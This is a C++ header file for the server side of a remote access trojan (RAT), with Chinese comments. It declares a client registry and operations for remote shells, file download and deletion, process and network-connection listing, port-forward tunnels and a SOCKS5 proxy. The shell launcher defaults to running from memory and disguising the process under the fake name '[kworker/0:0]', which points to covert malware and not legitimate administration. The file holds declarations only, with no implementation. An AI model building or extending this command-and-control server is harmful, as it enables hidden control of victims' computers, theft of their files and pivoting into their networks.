#ifndef RAT_SERVER_H
#define RAT_SERVER_H

#include "../Common/protocol.h"
#include <winsock2.h>
#include <ws2tcpip.h>
#include <vector>
#include <map>
#include <string>
#include <memory>
#include <atomic>
#include <thread>
#include <mutex>

#pragma comment(lib, "ws2_32.lib")

// 前向声明
class Socks5Server;

struct Client {
    uint32_t id;
    SOCKET sock;
    std::string ip;
    std::string hostname;
    std::string username;
    std::string os_info;
    uint32_t pid;
    std::string note;
    std::string comm_key; // 通讯密钥
    time_t connect_time;
    time_t last_heartbeat;
    bool connected;
    bool shell_running;
    std::string shell_output;
    std::string file_list;
    std::vector<uint8_t> downloaded_file;
    uint32_t download_total_chunks;
    uint32_t download_received_chunks;
    
    // 系统信息
    SysInfoPacket sysinfo;
    bool sysinfo_loaded;
    
    // 进程列表
    std::vector<ProcessItem> process_list;
    bool process_list_loaded;
    
    // 网络连接
    std::vector<NetStatItem> netstat_list;
    bool netstat_list_loaded;
    
    Client() : id(0), sock(INVALID_SOCKET), pid(0), connect_time(0), 
               last_heartbeat(0), connected(false), shell_running(false),
               download_total_chunks(0), download_received_chunks(0),
               sysinfo_loaded(false), process_list_loaded(false), netstat_list_loaded(false) {
        hostname = "Unknown";
        username = "Unknown";
        os_info = "Unknown";
        shell_output = "";
        file_list = "";
        note = "";
        memset(&sysinfo, 0, sizeof(sysinfo));
    }
};

// 端口转发连接
struct ForwardConnection {
    uint32_t conn_id;
    SOCKET sock;
    uint32_t tunnel_id;
    uint32_t client_id;
    std::thread* thread;
    bool running;
};

// 端口转发隧道
struct ForwardTunnel {
    uint32_t tunnel_id;
    uint32_t client_id;
    uint8_t type;  // 0=Local Forward, 1=Remote Forward
    SOCKET listen_sock;
    uint16_t listen_port;
    std::string target_host;
    uint16_t target_port;
    std::map<uint32_t, ForwardConnection*> connections;
    std::thread* accept_thread;
    bool running;
};

// 端口转发信息（用于UI显示，不包含指针）
struct ForwardTunnelInfo {
    uint32_t tunnel_id;
    uint32_t client_id;
    uint8_t type;
    uint16_t listen_port;
    std::string target_host;
    uint16_t target_port;
    size_t connection_count;
};

class RATServer {
public:
    RATServer();
    ~RATServer();
    
    bool Start(uint16_t port, const std::string& comm_key = "DefaultKey");
    void Stop();
    bool IsRunning() { return running.load(); }
    
    void SetDefaultCommKey(const std::string& key) { default_comm_key = key; }
    std::string GetDefaultCommKey() const { return default_comm_key; }
    
    std::vector<std::shared_ptr<Client>> GetClients();
    std::shared_ptr<Client> GetClient(uint32_t id);
    
    void StartShell(uint32_t client_id, const std::string& shell_cmd, bool use_memfd = false, const std::string& fake_name = "[kworker/0:0]");
    void StopShell(uint32_t client_id);
    void SendShellInput(uint32_t client_id, const std::string& input);
    void RequestFileList(uint32_t client_id, const std::string& path);
    void DownloadFile(uint32_t client_id, const std::string& filepath);
    void DeleteFile(uint32_t client_id, const std::string& filepath);
    void ExitClient(uint32_t client_id);
    
    // 端口转发
    uint32_t StartPortForward(uint32_t client_id, uint8_t type, uint16_t listen_port, 
                             const std::string& target_host, uint16_t target_port);
    void StopPortForward(uint32_t tunnel_id);
    std::vector<ForwardTunnelInfo> GetPortForwards();
    ForwardTunnel* GetPortForward(uint32_t tunnel_id);
    
    int SendPacket(SOCKET sock, uint8_t type, const void* data, uint32_t len);
    
    int GetOnlineCount();
    int GetTotalCount();
    uint16_t GetPort() { return port; }
    
    Socks5Server* GetSocks5Server();
    
private:
    void AcceptThread();
    void ClientThread(std::shared_ptr<Client> client);
    
    int RecvPacket(SOCKET sock, PacketHeader* hdr, char* buf, uint32_t buf_size);
    
    // 端口转发相关
    void LocalForwardAcceptThread(ForwardTunnel* tunnel);
    void ForwardDataThread(ForwardConnection* conn);
    void HandlePortForwardConnect(uint32_t tunnel_id, uint32_t conn_id);
    void HandlePortForwardData(uint32_t tunnel_id, uint32_t conn_id, const uint8_t* data, uint32_t len);
    void HandlePortForwardClose(uint32_t tunnel_id, uint32_t conn_id);
    
    std::atomic<bool> running;
    std::atomic<uint32_t> next_id;
    std::atomic<uint32_t> next_tunnel_id;
    std::atomic<uint32_t> next_conn_id;
    SOCKET server_sock;
    uint16_t port;
    std::string default_comm_key; // 默认通讯密钥
    
    std::map<uint32_t, std::shared_ptr<Client>> clients;
    std::map<uint32_t, ForwardTunnel*> forward_tunnels;
    Socks5Server* socks5_server;
};

#endif

